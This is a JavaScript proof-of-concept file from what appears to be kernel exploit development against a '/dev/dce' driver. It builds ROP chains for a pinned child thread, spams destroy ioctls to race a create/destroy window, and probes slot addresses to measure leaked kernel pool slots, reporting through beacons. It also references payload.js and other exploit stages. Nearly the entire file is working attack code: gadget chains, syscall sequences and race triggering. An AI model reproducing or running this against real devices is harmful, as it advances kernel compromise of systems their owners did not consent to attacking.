// Finding 6 — W1b-measure: does the create/destroy race leak pool slots?
//
// Steam reports converge (finding6-steer-F1.md): destroy reads the EOP's +0x18 at
// 0x808a12f4, but the slot is only marked busy later, inside the creator's post-
// unlock dce_alloc_eop (0x80e1c5de). If the destroy wins that gap it reads
// [E+0x18]==0, dce_free_eop(0,0x170) matches nothing, so the slot is never freed;
// the create then marks a *fresh* slot busy and registers its records -> that
// slot stays busy with no owner (leak) plus 5 orphan records.
//
// Detector (non-destructive): after the race, probe creates return the LOWEST
// free slot, so a leaked slot makes the probe VA index skip. Slot k is
// 0xc80004000 + k*0x200, size 0x170.
//
// Non-destructive by construction: single raced id 0x10 (<=1 live), warm
// create+destroy runs the init helper outside the race, probes are created and
// destroyed, no reclaim is sprayed.
//
// Swap over payload.js. Fallbacks: dce_race.js (v2), dce_shakedown.js (v0),
// dce_ceiling.js / dce_reuse.js (diagnostics), payload.probes.js, payload.f12.js.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
// O_RDWR (=2) from core.js — do not redeclare.
const SYS_THR_NEW = 0x1c7;
const SYS_THR_EXIT = 0x1af;
const SYS_CPUSET_SETAFFINITY = 0x1e8;
const DCE_IOCTL = 0xc0588212;
const OP_CREATE = 0;
const OP_DESTROY = 1;
const OP_QUERY = 2;

const ID_RACE = 0x10;
const ID_PROBE_A = 0x11;
const ID_PROBE_B = 0x12;

const CPU_LEVEL_WHICH = 3;
const CPU_WHICH_TID = 1;
const CPUSET_SIZE = 0x10;
const MAIN_CORE = 4;
const CHILD_CORE = 5;

const CHILD_DESTROYS = 48; // own buffer, not ROP-budget bound
const MAIN_ROUNDS = 6; // keeps the main chain well under ROP_LIMIT
const CHILD_DONE = 0xd02e;
const SLOT_BASE = 0xc80004000n;
const SLOT_STRIDE = 0x200n;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let leak = null;

function mk_dce_arg(op, id) {
  const a = malloc(0x58);
  for (let i = 0; i < 0x58; i += 8) write64(a + i, 0);
  write32(a + 0x00, op);
  write32(a + 0x04, id << 8); // id = (F>>8)&0x3f; gate needs F&0x3000
  return a;
}

function mk_cpuset_mask(core) {
  const m = malloc(CPUSET_SIZE);
  write64(m + 0, 0);
  write64(m + 8, 0);
  write8(m + (core >> 3), 1 << (core & 7));
  return m;
}

function poc_run() {
  const backing = native_context.stage.backing;
  const t = native_context.targets;

  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const create_arg = mk_dce_arg(OP_CREATE, ID_RACE);
  const query_arg = mk_dce_arg(OP_QUERY, ID_RACE);
  const destroy_arg = mk_dce_arg(OP_DESTROY, ID_RACE);
  const warm_create = mk_dce_arg(OP_CREATE, ID_RACE);
  const warm_destroy = mk_dce_arg(OP_DESTROY, ID_RACE);
  const probe_a = mk_dce_arg(OP_CREATE, ID_PROBE_A);
  const probe_b = mk_dce_arg(OP_CREATE, ID_PROBE_B);
  const probe_a_kill = mk_dce_arg(OP_DESTROY, ID_PROBE_A);
  const probe_b_kill = mk_dce_arg(OP_DESTROY, ID_PROBE_B);
  const main_mask = mk_cpuset_mask(MAIN_CORE);
  const child_mask = mk_cpuset_mask(CHILD_CORE);

  // ---- child: pin, unrolled destroy-spam on the raced id, mark, exit ----
  const child_rop = malloc(0x1800);
  const child_stack = malloc(0x100);
  const child_tls = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(child_tls + i, 0);
  const child_marker = malloc(8);
  write64(child_marker, 0);
  const thr_param = malloc(0x68);
  for (let i = 0; i < 0x68; i += 8) write64(thr_param + i, 0);

  const fd_slots = [];
  let p = child_rop;
  const emit = (v) => {
    write64(p, v);
    p += 8;
  };
  emit(t.pop_rax); emit(SYS_CPUSET_SETAFFINITY);
  emit(t.pop_rdi); emit(CPU_LEVEL_WHICH);
  emit(t.pop_rsi); emit(CPU_WHICH_TID);
  emit(t.pop_rdx); emit(-1);
  emit(t.pop_rcx); emit(CPUSET_SIZE);
  emit(t.pop_r8); emit(child_mask);
  emit(t.syscall_wrapper);
  for (let k = 0; k < CHILD_DESTROYS; k++) {
    emit(t.pop_rax); emit(SYS_IOCTL);
    emit(t.pop_rdi); fd_slots.push(p); emit(0); // fd patched by store_abs
    emit(t.pop_rsi); emit(DCE_IOCTL);
    emit(t.pop_rdx); emit(destroy_arg);
    emit(t.syscall_wrapper);
  }
  emit(t.pop_rdi); emit(child_marker);
  emit(t.pop_rax); emit(CHILD_DONE);
  emit(t.store_rax);
  emit(t.pop_rax); emit(SYS_THR_EXIT);
  emit(t.pop_rdi); emit(0);
  emit(t.syscall_wrapper);

  write64(child_stack + 0xe8, child_rop);
  write64(thr_param + 0x00, t.pop_rsp);
  write64(thr_param + 0x10, child_stack);
  write64(thr_param + 0x18, 0xf0);
  write64(thr_param + 0x20, child_tls);
  write64(thr_param + 0x28, 0x100);

  // ---- main: pin, open (fd -> ioctls + child ROP), warm init, spawn, race, probes ----
  const pin = poc_syscall(SYS_CPUSET_SETAFFINITY, [CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, main_mask]);
  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  op.socket = true;
  op.store_abs = fd_slots;
  const calls = [pin, op];

  const warm_c = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, warm_create]);
  warm_c.fd = true;
  const warm_d = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, warm_destroy]);
  warm_d.fd = true;
  calls.push(warm_c, warm_d); // init helper (copyout + gvmsw) runs here, outside the race

  const spawn = poc_syscall(SYS_THR_NEW, [thr_param, 0x68]);
  calls.push(spawn);

  for (let k = 0; k < MAIN_ROUNDS; k++) {
    const cr = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, create_arg]);
    cr.fd = true;
    const q = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, query_arg]);
    q.fd = true;
    calls.push(cr, q);
  }

  // settle the raced id first: a still-live 0x10 owns a slot and would look like
  // a leak to the probes; a destroy here either frees it or finds nothing.
  const settle = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, mk_dce_arg(OP_DESTROY, ID_RACE)]);
  settle.fd = true;
  calls.push(settle);

  // probes: lowest-free-slot VA reveals how many slots the race leaked
  for (const arg of [probe_a, probe_b]) {
    const c = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, arg]);
    c.fd = true;
    calls.push(c);
  }
  for (const arg of [probe_b_kill, probe_a_kill]) {
    const d = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, arg]);
    d.fd = true;
    calls.push(d);
  }

  // slots: 0 getpid, 1 pin, 2 open, 3 warm_create, 4 warm_destroy, 5 thr_new,
  //        6.. rounds (create,query), settle, then probe_a, probe_b,
  //        probe_b_kill, probe_a_kill
  const settle_slot = 6 + 2 * MAIN_ROUNDS;
  leak = {
    backing,
    marker_off: child_marker - backing,
    rounds: MAIN_ROUNDS,
    first_round_slot: 6,
    settle_slot,
    probe_a_slot: settle_slot + 1,
    probe_b_slot: settle_slot + 2,
    probe_a_off: probe_a - backing,
    probe_b_off: probe_b - backing,
  };
  return calls;
}

function leak_q(off) {
  const lo = stage_view.getUint32(off, true);
  const hi = stage_view.getUint32(off + 4, true);
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!leak) {
    beacon('LEAK', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const marker = stage_view.getUint32(leak.marker_off, true) >>> 0;

  beacon(
    'LEAK',
    `pin_main=${slot(1)} open=${slot(2)} warm=[${slot(3)},${slot(4)}] thr_new=${slot(5)} child_done=${marker === CHILD_DONE ? 1 : 0}(0x${marker.toString(16)})`,
  );
  flush_beacons();

  let creates = '';
  let queries = '';
  let fresh = 0;
  let gone = 0;
  for (let k = 0; k < leak.rounds; k++) {
    const cr = slot(leak.first_round_slot + 2 * k);
    const q = slot(leak.first_round_slot + 2 * k + 1);
    creates += (k ? ',' : '') + cr;
    queries += (k ? ',' : '') + q;
    if (cr === 0) fresh++;
    if (cr === 0 && q < 0) gone++;
  }
  beacon('LEAK', `create_raw=[${creates}] query_raw=[${queries}] fresh=${fresh} gone=${gone} settle=${slot(leak.settle_slot)}`);
  flush_beacons();

  const pa = slot(leak.probe_a_slot);
  const pb = slot(leak.probe_b_slot);
  const va = leak_q(leak.probe_a_off + 0x08);
  const vb = leak_q(leak.probe_b_off + 0x08);
  const idx = (v) => (v >= SLOT_BASE && v < SLOT_BASE + 32n * SLOT_STRIDE ? ((v - SLOT_BASE) / SLOT_STRIDE).toString() : '?');
  beacon(
    'LEAK',
    `probe_a ret=${pa} va=0x${va.toString(16)} slot=${idx(va)} | probe_b ret=${pb} va=0x${vb.toString(16)} slot=${idx(vb)}`,
  );
  flush_beacons();
  beacon(
    'LEAK',
    `verdict leaked_slots=${idx(va) === '?' ? 'unknown' : idx(va)} (0 = none; >0 = that many slots stuck busy by early-window destroy wins)`,
  );
  flush_beacons();
}
